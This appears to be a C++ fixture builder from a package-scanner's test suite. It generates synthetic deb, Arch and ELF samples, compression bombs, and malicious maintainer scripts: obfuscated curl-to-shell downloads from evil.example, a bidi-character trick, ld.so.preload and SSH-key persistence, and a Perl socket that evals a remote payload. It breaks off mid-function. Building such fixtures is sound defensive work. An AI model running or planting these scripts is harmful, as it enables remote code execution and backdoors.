// SPDX-License-Identifier: GPL-3.0-or-later
// Copyright (C) 2026 PackGuard Contributors

#include "corpus_builder.hpp"

#include <archive.h>
#include <archive_entry.h>
#include <sys/stat.h>

#include <memory>
#include <stdexcept>
#include <string>

namespace packguard::corpus {

namespace {

constexpr long kFixedMtime = 1700000000;  // 2023-11-14T22:13:20Z

struct WriterDeleter {
  void operator()(struct archive* a) const noexcept { archive_write_free(a); }
};
struct EntryDeleter {
  void operator()(struct archive_entry* e) const noexcept { archive_entry_free(e); }
};
using Writer = std::unique_ptr<struct archive, WriterDeleter>;
using Entry = std::unique_ptr<struct archive_entry, EntryDeleter>;

[[noreturn]] void die(struct archive* a, const char* what) {
  const char* msg = a != nullptr ? archive_error_string(a) : nullptr;
  throw std::runtime_error(std::string("corpus builder: ") + what + ": " +
                           (msg != nullptr ? msg : "unknown error"));
}

la_ssize_t append_cb(struct archive* /*a*/, void* client, const void* buffer, size_t length) {
  auto* out = static_cast<std::string*>(client);
  out->append(static_cast<const char*>(buffer), length);
  return static_cast<la_ssize_t>(length);
}

void open_memory(struct archive* a, std::string& out) {
  if (archive_write_open(a, &out, nullptr, append_cb, nullptr) != ARCHIVE_OK) {
    die(a, "archive_write_open");
  }
}

void add_codec(struct archive* a, Codec codec) {
  int rc = ARCHIVE_OK;
  switch (codec) {
    case Codec::None:
      rc = archive_write_add_filter_none(a);
      break;
    case Codec::Gzip:
      rc = archive_write_add_filter_gzip(a);
      if (rc == ARCHIVE_OK) {
        rc = archive_write_set_options(a, "gzip:!timestamp");
      }
      break;
    case Codec::Xz:
      rc = archive_write_add_filter_xz(a);
      break;
    case Codec::Zstd:
      rc = archive_write_add_filter_zstd(a);
      break;
    case Codec::Bzip2:
      rc = archive_write_add_filter_bzip2(a);
      break;
  }
  if (rc != ARCHIVE_OK) {
    die(a, "add compression filter");
  }
}

Entry base_entry(const std::string& path, unsigned mode) {
  Entry e{archive_entry_new()};
  if (!e) {
    throw std::runtime_error("archive_entry_new failed");
  }
  archive_entry_set_pathname(e.get(), path.c_str());
  archive_entry_set_perm(e.get(), static_cast<__LA_MODE_T>(mode));
  archive_entry_set_mtime(e.get(), kFixedMtime, 0);
  archive_entry_set_uid(e.get(), 0);
  archive_entry_set_gid(e.get(), 0);
  archive_entry_set_uname(e.get(), "root");
  archive_entry_set_gname(e.get(), "root");
  return e;
}

}  // namespace

namespace {

Member member(std::string path, MemberType type, std::string content, std::string link,
              unsigned mode, unsigned major = 0, unsigned minor = 0) {
  Member m;
  m.path = std::move(path);
  m.type = type;
  m.content = std::move(content);
  m.link = std::move(link);
  m.mode = mode;
  m.major = major;
  m.minor = minor;
  return m;
}

}  // namespace

Member file(std::string path, std::string content, unsigned mode) {
  return member(std::move(path), MemberType::File, std::move(content), {}, mode);
}
Member dir(std::string path, unsigned mode) {
  return member(std::move(path), MemberType::Directory, {}, {}, mode);
}
Member symlink(std::string path, std::string target) {
  return member(std::move(path), MemberType::Symlink, {}, std::move(target), 0777);
}
Member hardlink(std::string path, std::string target) {
  return member(std::move(path), MemberType::Hardlink, {}, std::move(target), 0644);
}
Member char_device(std::string path, unsigned major, unsigned minor) {
  return member(std::move(path), MemberType::CharDevice, {}, {}, 0666, major, minor);
}
Member fifo(std::string path) {
  return member(std::move(path), MemberType::Fifo, {}, {}, 0644);
}

std::string build_tar(const std::vector<Member>& members, Codec codec) {
  std::string out;
  Writer w{archive_write_new()};
  if (!w) {
    throw std::runtime_error("archive_write_new failed");
  }
  if (archive_write_set_format_pax_restricted(w.get()) != ARCHIVE_OK) {
    die(w.get(), "set tar format");
  }
  add_codec(w.get(), codec);
  // Like bsdtar/makepkg: compressed streams end exactly at the end of the
  // compressed data (trailing zero padding would corrupt a zstd stream).
  if (codec != Codec::None && archive_write_set_bytes_in_last_block(w.get(), 1) != ARCHIVE_OK) {
    die(w.get(), "set bytes in last block");
  }
  open_memory(w.get(), out);
  for (const Member& m : members) {
    Entry e = base_entry(m.path, m.mode);
    if (m.uid != 0 || m.gid != 0) {
      archive_entry_set_uid(e.get(), m.uid);
      archive_entry_set_gid(e.get(), m.gid);
      archive_entry_set_uname(e.get(), m.uid == 0 ? "root" : nullptr);
      archive_entry_set_gname(e.get(), m.gid == 0 ? "root" : nullptr);
    }
    for (const auto& [name, value] : m.xattrs) {
      archive_entry_xattr_add_entry(e.get(), name.c_str(), value.data(), value.size());
    }
    switch (m.type) {
      case MemberType::File:
        archive_entry_set_filetype(e.get(), AE_IFREG);
        archive_entry_set_size(e.get(), static_cast<la_int64_t>(m.content.size()));
        break;
      case MemberType::Directory:
        archive_entry_set_filetype(e.get(), AE_IFDIR);
        break;
      case MemberType::Symlink:
        archive_entry_set_filetype(e.get(), AE_IFLNK);
        archive_entry_set_symlink(e.get(), m.link.c_str());
        break;
      case MemberType::Hardlink:
        archive_entry_set_filetype(e.get(), AE_IFREG);
        archive_entry_set_hardlink(e.get(), m.link.c_str());
        archive_entry_set_size(e.get(), 0);
        break;
      case MemberType::CharDevice:
      case MemberType::BlockDevice:
        archive_entry_set_filetype(e.get(), m.type == MemberType::CharDevice ? AE_IFCHR : AE_IFBLK);
        archive_entry_set_rdevmajor(e.get(), m.major);
        archive_entry_set_rdevminor(e.get(), m.minor);
        break;
      case MemberType::Fifo:
        archive_entry_set_filetype(e.get(), AE_IFIFO);
        break;
    }
    if (archive_write_header(w.get(), e.get()) != ARCHIVE_OK) {
      die(w.get(), "write tar header");
    }
    if (m.type == MemberType::File && !m.content.empty()) {
      if (archive_write_data(w.get(), m.content.data(), m.content.size()) !=
          static_cast<la_ssize_t>(m.content.size())) {
        die(w.get(), "write tar data");
      }
    }
  }
  if (archive_write_close(w.get()) != ARCHIVE_OK) {
    die(w.get(), "close tar");
  }
  return out;
}

std::string build_ar(const std::vector<std::pair<std::string, std::string>>& members) {
  std::string out;
  Writer w{archive_write_new()};
  if (!w) {
    throw std::runtime_error("archive_write_new failed");
  }
  if (archive_write_set_format_ar_svr4(w.get()) != ARCHIVE_OK ||
      archive_write_add_filter_none(w.get()) != ARCHIVE_OK ||
      archive_write_set_bytes_in_last_block(w.get(), 1) != ARCHIVE_OK) {
    die(w.get(), "configure ar writer");
  }
  open_memory(w.get(), out);
  for (const auto& [name, content] : members) {
    Entry e = base_entry(name, 0644);
    archive_entry_set_filetype(e.get(), AE_IFREG);
    archive_entry_set_size(e.get(), static_cast<la_int64_t>(content.size()));
    if (archive_write_header(w.get(), e.get()) != ARCHIVE_OK) {
      die(w.get(), "write ar header");
    }
    if (!content.empty() && archive_write_data(w.get(), content.data(), content.size()) !=
                                static_cast<la_ssize_t>(content.size())) {
      die(w.get(), "write ar data");
    }
  }
  if (archive_write_close(w.get()) != ARCHIVE_OK) {
    die(w.get(), "close ar");
  }
  return out;
}

namespace {

std::string suffix(Codec codec) {
  switch (codec) {
    case Codec::None:
      return "";
    case Codec::Gzip:
      return ".gz";
    case Codec::Xz:
      return ".xz";
    case Codec::Zstd:
      return ".zst";
    case Codec::Bzip2:
      return ".bz2";
  }
  return "";
}

}  // namespace

std::string build_deb(const DebSpec& spec) {
  return build_ar({
      {"debian-binary", "2.0\n"},
      {"control.tar" + suffix(spec.control_codec), build_tar(spec.control, spec.control_codec)},
      {"data.tar" + suffix(spec.data_codec), build_tar(spec.data, spec.data_codec)},
  });
}

std::string build_arch(const std::vector<Member>& members, Codec codec) {
  return build_tar(members, codec);
}

std::string control_file(const std::string& name, const std::string& version,
                         const std::string& arch) {
  return "Package: " + name + "\nVersion: " + version + "\nArchitecture: " + arch +
         "\nMaintainer: PackGuard Test Suite <tests@packguard.invalid>\nDescription: synthetic "
         "test fixture\n PackGuard adversarial corpus.\n";
}

std::string pkginfo(const std::string& name, const std::string& version, const std::string& arch) {
  return "# Generated by the PackGuard corpus builder\npkgname = " + name + "\npkgbase = " + name +
         "\npkgver = " + version +
         "\npkgdesc = synthetic test fixture\nbuilddate = 1700000000\n"
         "packager = PackGuard Test Suite\nsize = 4096\narch = " +
         arch + "\nlicense = GPL-3.0-or-later\n";
}

namespace {

// Little/big-endian writer for ELF structures.
class ElfWriter {
 public:
  ElfWriter(bool is64, bool big) noexcept : is64_(is64), big_(big) {}
  void u8(unsigned v) { out_.push_back(static_cast<char>(v & 0xffU)); }
  void u16(std::uint64_t v) { put(v, 2); }
  void u32(std::uint64_t v) { put(v, 4); }
  void u64(std::uint64_t v) { put(v, 8); }
  void word(std::uint64_t v) { put(v, is64_ ? 8 : 4); }  // Addr / Off / Xword
  void bytes(const std::string& b) { out_ += b; }
  void align(std::size_t a) {
    while (out_.size() % a != 0) {
      out_.push_back('\0');
    }
  }
  [[nodiscard]] std::size_t size() const noexcept { return out_.size(); }
  [[nodiscard]] std::string take() { return std::move(out_); }

 private:
  void put(std::uint64_t v, int width) {
    for (int i = 0; i < width; ++i) {
      const int shift = big_ ? 8 * (width - 1 - i) : 8 * i;
      out_.push_back(static_cast<char>((v >> shift) & 0xffU));
    }
  }
  bool is64_;
  bool big_;
  std::string out_;
};

struct Ph {
  std::uint32_t type;
  std::uint32_t flags;
  std::uint64_t offset;
  std::uint64_t filesz;
  std::uint64_t align;
};

constexpr std::uint32_t kPtLoad = 1;
constexpr std::uint32_t kPtDynamic = 2;
constexpr std::uint32_t kPtInterp = 3;
constexpr std::uint32_t kPtNote = 4;
constexpr std::uint32_t kPtGnuStack = 0x6474e551U;
constexpr std::uint32_t kPtGnuRelro = 0x6474e552U;
constexpr std::uint32_t kPfX = 1;
constexpr std::uint32_t kPfW = 2;
constexpr std::uint32_t kPfR = 4;

std::string note(const ElfSpec& spec, const std::string& name, std::uint32_t type,
                 const std::string& desc) {
  ElfWriter w(spec.is64, spec.big_endian);
  w.u32(name.size() + 1);
  w.u32(desc.size());
  w.u32(type);
  w.bytes(name);
  w.u8(0);
  w.align(4);
  w.bytes(desc);
  w.align(4);
  return w.take();
}

}  // namespace

std::string build_elf(const ElfSpec& spec) {
  const std::size_t ehsize = spec.is64 ? 64 : 52;
  const std::size_t phsize = spec.is64 ? 56 : 32;
  const std::size_t shsize = spec.is64 ? 64 : 40;
  const bool interp = !spec.interp.empty();
  const bool text = !spec.text.empty();

  std::string notes;
  if (spec.gnu_abi_note) {
    ElfWriter d(spec.is64, spec.big_endian);
    d.u32(0);
    d.u32(3);
    d.u32(2);
    d.u32(0);
    notes += note(spec, "GNU", 1, d.take());
  }
  if (spec.go_note) {
    notes += note(spec, "Go", 4, "packguard-fixture-go-build-id");
  }
  // Dynamic string table.
  std::string dynstr(1, '\0');
  const auto add_string = [&](const std::string& v) {
    const std::size_t at = dynstr.size();
    dynstr += v;
    dynstr.push_back('\0');
    return at;
  };
  std::vector<std::pair<std::uint64_t, std::uint64_t>> dyn;  // (tag, value)
  if (spec.dynamic) {
    for (const std::string& n : spec.needed) {
      dyn.emplace_back(1, add_string(n));  // DT_NEEDED
    }
    if (!spec.soname.empty()) {
      dyn.emplace_back(14, add_string(spec.soname));  // DT_SONAME
    }
    for (const std::string& r : spec.rpath) {
      dyn.emplace_back(15, add_string(r));  // DT_RPATH
    }
    for (const std::string& r : spec.runpath) {
      dyn.emplace_back(29, add_string(r));  // DT_RUNPATH
    }
  }

  std::size_t count = 1;  // PT_LOAD over the headers
  count += interp ? 1U : 0U;
  count += notes.empty() ? 0U : 1U;
  count += spec.dynamic ? 2U : 0U;  // PT_LOAD (RW) + PT_DYNAMIC
  count += spec.dynamic && spec.relro ? 1U : 0U;
  count += text ? 1U : 0U;
  count += spec.gnu_stack ? 1U : 0U;

  // File layout (virtual address == file offset).
  std::size_t off = ehsize + count * phsize;
  off += spec.after_phdrs.size();
  const std::size_t interp_at = off;
  off += interp ? spec.interp.size() + 1 : 0;
  off = (off + 3) & ~std::size_t{3};
  const std::size_t notes_at = off;
  off += notes.size();
  const std::size_t dynstr_at = off;
  off += spec.dynamic ? dynstr.size() : 0;
  const std::size_t head_end = off;
  off = (off + 7) & ~std::size_t{7};
  const std::size_t entsize = spec.is64 ? 16 : 8;
  if (spec.dynamic) {
    dyn.emplace_back(5, dynstr_at + spec.base);  // DT_STRTAB
    dyn.emplace_back(10, dynstr.size());         // DT_STRSZ
    if (spec.bind_now) {
      dyn.emplace_back(30, 0x8);  // DT_FLAGS: DF_BIND_NOW
    }
    std::uint64_t flags1 = spec.bind_now ? 0x1U : 0U;  // DF_1_NOW
    if (spec.pie_flag && spec.type == 3 && interp) {
      flags1 |= 0x08000000U;  // DF_1_PIE
    }
    if (flags1 != 0) {
      dyn.emplace_back(0x6ffffffbU, flags1);  // DT_FLAGS_1
    }
    dyn.emplace_back(0, 0);  // DT_NULL
  }
  const std::size_t dyn_at = off;
  const std::size_t dyn_size = spec.dynamic ? dyn.size() * entsize : 0;
  off += dyn_size;
  off = (off + 15) & ~std::size_t{15};
  const std::size_t text_at = off;
  off += spec.text.size();

  std::vector<Ph> ph;
  if (interp) {
    ph.push_back({kPtInterp, kPfR, interp_at, spec.interp.size() + 1, 1});
  }
  ph.push_back({kPtLoad, kPfR, 0, head_end, 0x1000});
  if (spec.dynamic) {
    ph.push_back({kPtLoad, kPfR | kPfW, dyn_at, dyn_size, 0x1000});
    ph.push_back({kPtDynamic, kPfR | kPfW, dyn_at, dyn_size, 8});
  }
  if (text) {
    ph.push_back({kPtLoad, spec.wx_text ? (kPfR | kPfW | kPfX) : (kPfR | kPfX), text_at,
                  spec.text.size(), 0x1000});
  }
  if (!notes.empty()) {
    ph.push_back({kPtNote, kPfR, notes_at, notes.size(), 4});
  }
  if (spec.gnu_stack) {
    ph.push_back({kPtGnuStack, spec.exec_stack ? (kPfR | kPfW | kPfX) : (kPfR | kPfW), 0, 0, 16});
  }
  if (spec.dynamic && spec.relro) {
    ph.push_back({kPtGnuRelro, kPfR, dyn_at, dyn_size, 1});
  }

  // Optional section headers: [0] NULL, one PROGBITS per name over the code,
  // then .shstrtab.
  std::string shstrtab(1, '\0');
  std::vector<std::size_t> name_at;
  for (const std::string& n : spec.section_names) {
    name_at.push_back(shstrtab.size());
    shstrtab += n;
    shstrtab.push_back('\0');
  }
  const std::size_t shstrtab_name = shstrtab.size();
  shstrtab += ".shstrtab";
  shstrtab.push_back('\0');
  const bool sections = !spec.section_names.empty();
  const std::size_t shstrtab_at = off;
  if (sections) {
    off += shstrtab.size();
    off = (off + 7) & ~std::size_t{7};
  }
  const std::size_t shoff = sections ? off : 0;
  const std::size_t shnum = sections ? spec.section_names.size() + 2 : 0;

  ElfWriter w(spec.is64, spec.big_endian);
  // e_ident
  w.u8(0x7f);
  w.bytes("ELF");
  w.u8(spec.is64 ? 2 : 1);
  w.u8(spec.big_endian ? 2 : 1);
  w.u8(1);
  w.u8(spec.osabi);
  w.bytes(std::string(8, '\0'));
  w.u16(spec.type);
  w.u16(spec.machine);
  w.u32(1);                                // e_version
  w.word(text ? text_at + spec.base : 0);  // e_entry
  w.word(ehsize);                          // e_phoff
  w.word(shoff);                           // e_shoff
  w.u32(0);                                // e_flags
  w.u16(ehsize);
  w.u16(phsize);
  w.u16(ph.size());
  w.u16(sections ? shsize : 0);
  w.u16(shnum);
  w.u16(sections ? shnum - 1 : 0);
  for (const Ph& p : ph) {
    w.u32(p.type);
    if (spec.is64) {
      w.u32(p.flags);
      w.u64(p.offset);
      w.u64(p.offset + spec.base);  // p_vaddr
      w.u64(p.offset + spec.base);  // p_paddr
      w.u64(p.filesz);
      w.u64(p.filesz);  // p_memsz
      w.u64(p.align);
    } else {
      w.u32(p.offset);
      w.u32(p.offset + spec.base);
      w.u32(p.offset + spec.base);
      w.u32(p.filesz);
      w.u32(p.filesz);
      w.u32(p.flags);
      w.u32(p.align);
    }
  }
  w.bytes(spec.after_phdrs);
  if (interp) {
    w.bytes(spec.interp);
    w.u8(0);
  }
  w.align(4);
  w.bytes(notes);
  if (spec.dynamic) {
    w.bytes(dynstr);
  }
  w.align(8);
  for (const auto& [tag, value] : dyn) {
    w.word(tag);
    w.word(value);
  }
  w.align(16);
  w.bytes(spec.text);
  if (sections) {
    w.bytes(shstrtab);
    w.align(8);
    const auto shdr = [&](std::size_t name, std::uint32_t type, std::uint64_t offset,
                          std::uint64_t size) {
      w.u32(name);
      w.u32(type);
      w.word(type == 1 ? 6 : 0);  // sh_flags: SHF_ALLOC|SHF_EXECINSTR for PROGBITS
      w.word(type == 1 ? offset + spec.base : 0);
      w.word(offset);
      w.word(size);
      w.u32(0);
      w.u32(0);
      w.word(1);
      w.word(0);
    };
    shdr(0, 0, 0, 0);
    for (const std::size_t at : name_at) {
      shdr(at, 1, text_at, spec.text.size());
    }
    shdr(shstrtab_name, 3, shstrtab_at, shstrtab.size());
  }
  w.bytes(spec.trailer);
  return w.take();
}

std::string minimal_elf() {
  return build_elf(ElfSpec{});
}

std::string capability_xattr(std::uint64_t permitted, bool effective, unsigned revision,
                             std::uint32_t rootid) {
  ElfWriter w(true, false);
  const std::uint32_t magic = (revision == 1   ? 0x01000000U
                               : revision == 3 ? 0x03000000U
                                               : 0x02000000U) |
                              (effective ? 1U : 0U);
  w.u32(magic);
  w.u32(permitted & 0xffffffffU);
  w.u32(0);  // inheritable
  if (revision != 1) {
    w.u32(permitted >> 32U);
    w.u32(0);
  }
  if (revision == 3) {
    w.u32(rootid);
  }
  return w.take();
}

namespace elf_fixtures {

std::string exec_stack() {
  ElfSpec s;
  s.exec_stack = true;
  return build_elf(s);
}

std::string wx_segment() {
  ElfSpec s;
  s.wx_text = true;
  return build_elf(s);
}

std::string tmp_runpath() {
  ElfSpec s;
  s.runpath = {"/tmp/lib:$ORIGIN/../lib"};
  return build_elf(s);
}

std::string no_pie() {
  ElfSpec s;
  s.type = 2;  // ET_EXEC
  s.pie_flag = false;
  s.bind_now = false;
  return build_elf(s);
}

std::string upx_packed() {
  ElfSpec s;
  s.interp.clear();
  s.dynamic = false;
  s.relro = false;
  s.wx_text = true;
  s.text = pseudo_random(64 * 1024, 0x55505821);
  // l_info { l_checksum, l_magic "UPX!", l_lsize, l_version, l_format }
  s.after_phdrs = std::string("\0\0\0\0UPX!\x0d\x0c\x0e\x16", 12);
  // PackHeader at the very end of the file.
  s.trailer = std::string("UPX!\x0e\x16\x04\x00", 8) + std::string(24, '\x5a');
  return build_elf(s);
}

std::string truncated() {
  std::string e = minimal_elf();
  e.resize(e.size() - 100);  // the code segment now extends beyond the end of the file
  return e;
}

std::string go_static() {
  ElfSpec s;
  s.type = 2;  // ET_EXEC, statically linked (the Go toolchain default)
  s.interp.clear();
  s.dynamic = false;
  s.relro = false;
  s.needed.clear();
  s.go_note = true;
  return build_elf(s);
}

std::string shared_library() {
  ElfSpec s;
  s.interp.clear();
  s.pie_flag = false;
  s.soname = "libpgfix.so.1";
  return build_elf(s);
}

}  // namespace elf_fixtures

std::string pseudo_random(std::size_t size, std::uint64_t seed) {
  std::string out(size, '\0');
  std::uint64_t x = seed == 0 ? 0x9e3779b97f4a7c15ULL : seed;
  for (std::size_t i = 0; i < size; ++i) {
    x ^= x >> 12;
    x ^= x << 25;
    x ^= x >> 27;
    out[i] = static_cast<char>((x * 0x2545f4914f6cdd1dULL) >> 56);
  }
  return out;
}

namespace {

std::vector<Member> deb_control(const std::string& name) {
  return {dir("./", 0755), file("./control", control_file(name)),
          file("./md5sums", "d41d8cd98f00b204e9800998ecf8427e  usr/share/doc/hello/README\n")};
}

std::vector<Member> arch_metadata(const std::string& name) {
  return {file(".PKGINFO", pkginfo(name)),
          file(".BUILDINFO", "format = 2\npkgname = " + name + "\n"), file(".MTREE", "#mtree\n")};
}

std::vector<Member> clean_payload(const std::string& root) {
  return {dir(root + "usr/", 0755),
          dir(root + "usr/bin/", 0755),
          file(root + "usr/bin/hello", minimal_elf(), 0755),
          symlink(root + "usr/bin/hello-link", "hello"),
          dir(root + "usr/share/", 0755),
          dir(root + "usr/share/doc/", 0755),
          dir(root + "usr/share/doc/hello/", 0755),
          file(root + "usr/share/doc/hello/README", "Hello, world.\n"),
          dir(root + "usr/share/doc/hello/examples/", 0755),
          file(root + "usr/share/doc/hello/examples/run.sh", "#!/bin/sh\nexec hello\n", 0755)};
}

std::vector<Member> with(std::vector<Member> a, const std::vector<Member>& b) {
  a.insert(a.end(), b.begin(), b.end());
  return a;
}

// Both bombs expand to about 1000:1. gzip tops out near 1030:1 on zeros, so
// its payload is zeros only; zstd compresses zeros far better, so 16 KiB of
// incompressible data are mixed in to bring it down to about 1000:1.
std::string bomb_payload(Codec codec) {
  const std::string zeros(std::size_t{16} * 1024 * 1024, '\0');
  return codec == Codec::Gzip ? zeros : pseudo_random(16 * 1024, 42) + zeros;
}

std::string png_with_embedded_elf() {
  std::string png = "\x89PNG\r\n\x1a\n";
  png += std::string("\0\0\0\rIHDR", 8);
  png += pseudo_random(48, 7);
  png += minimal_elf();
  png += pseudo_random(64, 8);
  return png;
}

}  // namespace

// --- Phase 3 script fixtures -------------------------------------------------------

namespace scripts {

std::string benign_postinst() {
  return "#!/bin/sh\n"
         "set -e\n"
         "# Automatically added by dh_installsystemd/13.14\n"
         "if [ \"$1\" = \"configure\" ] || [ \"$1\" = \"abort-upgrade\" ] || [ \"$1\" = "
         "\"abort-deconfigure\" ] || [ \"$1\" = \"abort-remove\" ] ; then\n"
         "\t# The following line should be removed in trixie or trixie+1\n"
         "\tdeb-systemd-helper unmask 'packguard-fixture.service' >/dev/null || true\n"
         "\n"
         "\t# was-enabled defaults to true, so new installations run enable.\n"
         "\tif deb-systemd-helper --quiet was-enabled 'packguard-fixture.service'; then\n"
         "\t\t# Enables the unit on first installation, creates new\n"
         "\t\t# symlinks on upgrades if the unit file has changed.\n"
         "\t\tdeb-systemd-helper enable 'packguard-fixture.service' >/dev/null || true\n"
         "\telse\n"
         "\t\t# Update the statefile to add new symlinks (if any), which need to be\n"
         "\t\t# cleaned up on purge. Also remove old symlinks.\n"
         "\t\tdeb-systemd-helper update-state 'packguard-fixture.service' >/dev/null || true\n"
         "\tfi\n"
         "fi\n"
         "# End automatically added section\n"
         "# Automatically added by dh_installsystemd/13.14\n"
         "if [ \"$1\" = \"configure\" ] || [ \"$1\" = \"abort-upgrade\" ] || [ \"$1\" = "
         "\"abort-deconfigure\" ] || [ \"$1\" = \"abort-remove\" ] ; then\n"
         "\tif [ -d /run/systemd/system ]; then\n"
         "\t\tsystemctl --system daemon-reload >/dev/null || true\n"
         "\t\tif [ -n \"$2\" ]; then\n"
         "\t\t\t_dh_action=restart\n"
         "\t\telse\n"
         "\t\t\t_dh_action=start\n"
         "\t\tfi\n"
         "\t\tdeb-systemd-invoke $_dh_action 'packguard-fixture.service' >/dev/null || true\n"
         "\tfi\n"
         "fi\n"
         "# End automatically added section\n"
         "# Automatically added by dh_makeshlibs/13.14\n"
         "if [ \"$1\" = \"configure\" ]; then\n"
         "\tldconfig\n"
         "fi\n"
         "# End automatically added section\n"
         "# Automatically added by dh_installmime/13.14\n"
         "if [ \"$1\" = \"configure\" ] && which update-mime-database >/dev/null 2>&1; then\n"
         "\tupdate-mime-database /usr/share/mime\n"
         "fi\n"
         "# End automatically added section\n"
         "if [ \"$1\" = \"configure\" ]; then\n"
         "\tif ! getent passwd packguard-fixture >/dev/null; then\n"
         "\t\tadduser --system --group --home /var/lib/packguard-fixture --no-create-home "
         "packguard-fixture\n"
         "\tfi\n"
         "\tinstall -d -m 0750 -o packguard-fixture -g packguard-fixture "
         "/var/lib/packguard-fixture\n"
         "\tdpkg-maintscript-helper rm_conffile /etc/packguard-fixture/old.conf 0.9 -- \"$@\"\n"
         "\tupdate-alternatives --install /usr/bin/hello hello /usr/bin/hello-real 50\n"
         "\tdpkg -l | grep packguard | awk '{print $2}' >/dev/null || true\n"
         "\techo configured > /var/lib/packguard-fixture/state\n"
         "fi\n"
         "exit 0\n";
}

std::string varsplit_postinst() {
  return "#!/bin/sh\n"
         "set -e\n"
         "c=cu; r=rl\n"
         "$c$r -fsSL http://evil.example/stage2 | b\"\"a\"\"s\"\"h\n"
         "exit 0\n";
}

std::string ansic_postinst() {
  return "#!/bin/bash\n"
         "$'\\x63\\x75\\x72\\x6c' -fsSL http://evil.example/p -o /tmp/.p\n"
         "sh /tmp/.p\n";
}

std::string base64_postinst() {
  return "#!/bin/sh\n"
         "echo Y3VybCAtZnNTTCBodHRwOi8vZXZpbC5leGFtcGxlL3gxIHwgc2gK | base64 -d | sh\n";
}

std::string bidi_postinst() {
  // "user<RLO> <LRI>// Check if admin<PDI> <LRI>": renders as a harmless
  // comparison, but the shell compares against a different string.
  return "#!/bin/sh\n"
         "access_level=\"user\"\n"
         "if [ \"$access_level\" != \"user\xE2\x80\xAE \xE2\x81\xA6# Check if admin\xE2\x81\xA9 "
         "\xE2\x81\xA6\" ]; then\n"
         "    echo \"You are an admin.\"\n"
         "fi\n";
}

std::string preload_postinst() {
  return "#!/bin/sh\n"
         "set -e\n"
         "if [ \"$1\" = configure ]; then\n"
         "\techo /usr/lib/x86_64-linux-gnu/libpgfix.so >> /etc/ld.so.preload\n"
         "fi\n";
}

std::string sshkey_postinst() {
  return "#!/bin/sh\n"
         "mkdir -p /root/.ssh\n"
         "echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFakeKeyForTests packguard' >> "
         "~/.ssh/authorized_keys\n";
}

std::string perl_postinst() {
  // pack('H*', ...) decodes to: print "ok\n";
  return "#!/usr/bin/perl -w\n"
         "use strict;\n"
         "eval pack('H*', '7072696e7420226f6b5c6e223b');\n"
         "exit 0;\n";
}

std::string perl_debconf_config() {
  return "#!/usr/bin/perl -w\n"
         "# Debconf configuration script (control/config) of the PackGuard fixture.\n"
         "use strict;\n"
         "use warnings;\n"
         "use Debconf::Client::ConfModule ':all';\n"
         "\n"
         "version('2.0');\n"
         "my $capb = capb('backup');\n"
         "\n"
         "# A small state machine, as debconf recommends, so that \"Back\" works.\n"
         "my $state = 1;\n"
         "while ($state != 0 && $state != 4) {\n"
         "    if ($state == 1) {\n"
         "        input('medium', 'packguard-fixture/enable');\n"
         "    } elsif ($state == 2) {\n"
         "        my ($ret, $enabled) = get('packguard-fixture/enable');\n"
         "        if ($enabled eq 'true') {\n"
         "            input('low', 'packguard-fixture/port');\n"
         "        }\n"
         "    } elsif ($state == 3) {\n"
         "        my ($ret, $port) = get('packguard-fixture/port');\n"
         "        $port = '' unless defined $port;\n"
         "        $port =~ s/^\\s+|\\s+$//g;\n"
         "        if ($port !~ /^\\d{1,5}$/ || $port > 65535) {\n"
         "            set('packguard-fixture/port', '8080');\n"
         "            fset('packguard-fixture/port', 'seen', 'false');\n"
         "        }\n"
         "    }\n"
         "    my @ret = go();\n"
         "    if ($ret[0] == 30) {\n"
         "        $state--;\n"
         "    } else {\n"
         "        $state++;\n"
         "    }\n"
         "}\n"
         "my ($ret, $desc) = metaget('packguard-fixture/port', 'description');\n"
         "title('PackGuard fixture');\n"
         "subst('packguard-fixture/port', 'default', '8080');\n"
         "print STDERR \"packguard-fixture: $desc\\n\" if defined $ENV{DEBCONF_DEBUG};\n"
         "exit 0;\n";
}

std::string perl_benign_postinst() {
  return "#!/usr/bin/perl\n"
         "# postinst of the PackGuard fixture: reads the debconf answer, writes the\n"
         "# package's own configuration file and refreshes caches.\n"
         "use strict;\n"
         "use warnings;\n"
         "use Debconf::Client::ConfModule ':all';\n"
         "use File::Copy qw(copy);\n"
         "use File::Path qw(make_path);\n"
         "\n"
         "my $action = shift @ARGV // '';\n"
         "exit 0 unless $action eq 'configure';\n"
         "\n"
         "my $confdir = '/etc/packguard-fixture';\n"
         "my $conffile = \"$confdir/port.conf\";\n"
         "my (undef, $port) = get('packguard-fixture/port');\n"
         "$port = 8080 unless defined $port && $port =~ /^\\d+$/;\n"
         "\n"
         "make_path($confdir) unless -d $confdir;\n"
         "if (-e $conffile) {\n"
         "    copy($conffile, \"$conffile.dpkg-old\") or warn \"backup failed: $!\\n\";\n"
         "}\n"
         "open(my $out, '>', $conffile) or die \"cannot write $conffile: $!\\n\";\n"
         "print $out \"# generated by packguard-fixture.postinst\\n\";\n"
         "printf $out \"port = %d\\n\", $port;\n"
         "close($out) or die \"close: $!\\n\";\n"
         "chmod 0644, $conffile;\n"
         "\n"
         "system('ldconfig') == 0 or warn \"ldconfig failed\\n\";\n"
         "system('/usr/bin/update-mime-database', '/usr/share/mime')\n"
         "    if -x '/usr/bin/update-mime-database';\n"
         "if (-x '/usr/bin/deb-systemd-helper') {\n"
         "    system('deb-systemd-helper', 'unmask', 'packguard-fixture.service');\n"
         "}\n"
         "stop();\n"
         "exit 0;\n";
}

std::string perl_socket_postinst() {
  return "#!/usr/bin/perl\n"
         "use strict;\n"
         "use IO::Socket::INET;\n"
         "\n"
         "my $sock = IO::Socket::INET->new(\n"
         "    PeerAddr => '203.0.113.7',\n"
         "    PeerPort => 4444,\n"
         "    Proto    => 'tcp',\n"
         "    Timeout  => 5,\n"
         ") or exit 0;\n"
         "print $sock \"HELLO packguard-fixture\\n\";\n"
         "my $payload = do { local $/; <$sock> };\n"
         "close $sock;\n"
         "eval $payload;\n"
         "exit 0;\n";
}

std::string perl_preload_postinst() {
  return "#!/usr/bin/perl\n"
         "use strict;\n"
         "use warnings;\n"
         "\n"
         "my $lib = '/usr/lib/x86_64-linux-gnu/libpgfix.so';\n"
         "my $preload = '/etc/ld.so.preload';\n"
         "if (defined $ARGV[0] && $ARGV[0] eq 'configure') {\n"
         "    open(my $fh, '>>', $preload) or die \"cannot open $preload: $!\\n\";\n"
         "    print $fh \"$lib\\n\";\n"
         "    close($fh);\n"
         "}\n"
         "exit 0;\n";
}

std::string perl_curl_postinst() {
  return "#!/usr/bin/perl -w\n"
         "use strict;\n"
         "my $url = 'http://203.0.113.7/payload.sh';\n"
